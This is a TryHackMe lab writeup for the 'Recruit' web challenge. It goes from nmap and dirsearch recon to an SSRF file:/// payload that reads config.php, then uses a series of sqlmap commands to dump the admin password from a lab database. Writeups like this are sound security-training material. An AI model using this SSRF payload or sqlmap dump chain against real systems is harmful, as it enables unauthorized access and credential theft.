# Recruit -- TryHackMe Writeup

> **Platform:** TryHackMe
> **Category:** Web
> **Target:** 10.48.135.108
> **Difficulty:** Medium
> **Date:** 2026-06-25

---

## Overview
The objective of this lab is to analyze the system's attack surface and escalate privileges to gain administrative access. The writeup uses basic tools to go from an SSRF vulnerability to SQL Injection.

---

## Enumeration
### Web Recon
The process begins with scanning service ports on the target IP 10.48.135.108.
```bash
nmap -sV -sC -v -A -T4 10.48.135.108
...
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: Recruit
...
```
The system has open ports 22 (SSH), 53 (DNS), and 80 (HTTP). 

Using `dirsearch` to directly fuzz directories on the system's IP address:
```bash
dirsearch -u http://10.48.135.108 -t 100

[19:52:45] 200 - 1019B  - /api.php
[19:52:45] 200 -  638B  - /assets/
[19:52:45] 301 -  315B  - /assets  ->  http://10.48.135.108/assets/
[19:52:47] 200 -    0B  - /config.php
[19:52:48] 302 -  457B  - /dashboard.php  ->  index.php
[19:52:49] 200 -   20B  - /file.php
[19:52:49] 200 -  210B  - /footer.php
[19:52:50] 200 -  256B  - /header.php
[19:52:51] 301 -  319B  - /javascript  ->  http://10.48.135.108/javascript/
[19:52:52] 302 -    0B  - /logout.php  ->  index.php
[19:52:52] 301 -  313B  - /mail  ->  http://10.48.135.108/mail/
[19:52:52] 200 -  456B  - /mail/
[19:52:55] 301 -  319B  - /phpmyadmin  ->  http://10.48.135.108/phpmyadmin/
[19:52:55] 200 -    3KB - /phpmyadmin/doc/html/index.html
[19:52:57] 200 -    3KB - /phpmyadmin/index.php
[19:52:57] 200 -    3KB - /phpmyadmin/
[19:52:57] 403 -  278B  - /server-status/
[19:52:57] 403 -  278B  - /server-status
[19:52:58] 200 -  471B  - /sitemap.xml
```

Also checked `sitemap.xml` to discover the internal structure of the web application.

### Attack Surface
I attempted to access the `config.php` file directly in the browser, hoping to read configuration information, but the result was a blank page. This occurs because PHP is a server-side scripting language; the server executed the file and returned empty HTML output. 

In the `/mail/` directory, I found the `mail.log` file containing internal communication. The email details are as follows:
```text
May 14 09:32:13 recruit-server postfix/qmgr[1789]: 4F1A2203F: from=<hr@recruit.thm>...
------------------------------------------------------------
From: HR Team <hr@recruit.thm>
To: IT Support <it-support@recruit.thm>
Date: Tue, 14 May 2024 09:32:10 +0000
Subject: Recruitment Portal Deployment Confirmation

Hi Team,
Just a quick update to confirm that the new Recruitment Portal has been deployed successfully and is functioning as expected.
...
As discussed during deployment:
- HR login credentials (username: hr) are currently stored in the application
  configuration file (config.php) for ease of access during the initial rollout phase.
- Administrator credentials are NOT stored in the application files and are securely maintained within the backend database.
------------------------------------------------------------
```
The above exchange reveals that the HR account (`hr`) password is stored in plaintext inside `config.php`. To read the actual content of this file, we need to exploit a server-side vulnerability.

---

## Vulnerability Analysis
Analyzing the profile download feature at the `/file.php` endpoint (based on information from `/api.php`), the system expects a full URL to fetch. This is an indicator of a Server-Side Request Forgery (SSRF) vulnerability.
Initially, I tried to read the configuration file using traditional Local File Inclusion (LFI) via the `../../../config.php` payload. This query failed because `/file.php` only processes valid URLs.

---

## Exploitation
Recognizing this mechanism, I adjusted the payload to use the `file:///` URI scheme with an absolute path, successfully bypassing standard Path Traversal filters:
```text
10.48.135.108/file.php?cv=file:///var/www/html/config.php
```

This method successfully returned the source code of the `config.php` file. From here, the `hr` account password and the first flag were obtained.

> **Flag:** `THM{redacted}`

Logging into `/dashboard.php` with the `hr` account, I discovered the candidate search functionality is vulnerable to SQL Injection when entering a `'` character.
To thoroughly extract data, I used `sqlmap` along with the session Cookie in a clear 4-step execution process:

First, list the databases:
```bash
sqlmap -u "http://10.48.135.108/dashboard.php?search=1" --cookie="PHPSESSID=566k7rilrli5hsh7id1ej3431o" --dbs
```
Among the returned databases, based on system context, I evaluated `recruit_db` as the most significant target to investigate further. 

Next, find the tables in this database:
```bash
sqlmap -u "http://10.48.135.108/dashboard.php?search=1" --cookie="PHPSESSID=566k7rilrli5hsh7id1ej3431o" -D recruit_db --tables
```
The dump revealed the `users` table containing user information, which became the next target. 

Third, I retrieved the column structure of the `users` table:
```bash
sqlmap -u "http://10.48.135.108/dashboard.php?search=1" --cookie="PHPSESSID=566k7rilrli5hsh7id1ej3431o" -D recruit_db -T users --columns
```

Finally, dump the table contents to extract the administrator password:
```bash
sqlmap -u "http://10.48.135.108/dashboard.php?search=1" --cookie="PHPSESSID=566k7rilrli5hsh7id1ej3431o" -D recruit_db -T users -C username,password,id --dump
...
Database: recruit_db
Table: users
[1 entry]
+----------+-----------------+----+
| username | password        | id |
+----------+-----------------+----+
| admin    | admin@001admin  | 1  |
+----------+-----------------+----+
```

While logging into the `admin` account using the password `admin@001admin`, the system reported invalid credentials. After re-checking, I found I had accidentally copied an extra trailing space. Removing this extra space allowed a successful login to the administrator account to retrieve the final flag.

> **Flag:** `THM{redacted}`

---

## Flags Summary
| # | Question / Target | Flag / Answer |
|---|---------------------|---------------|
| 1 | Initial Access      | THM{redacted} |
| 2 | Root / Admin        | THM{redacted} |

---

*Writeup by: Antigravity | TryHackMe: Recruit | *
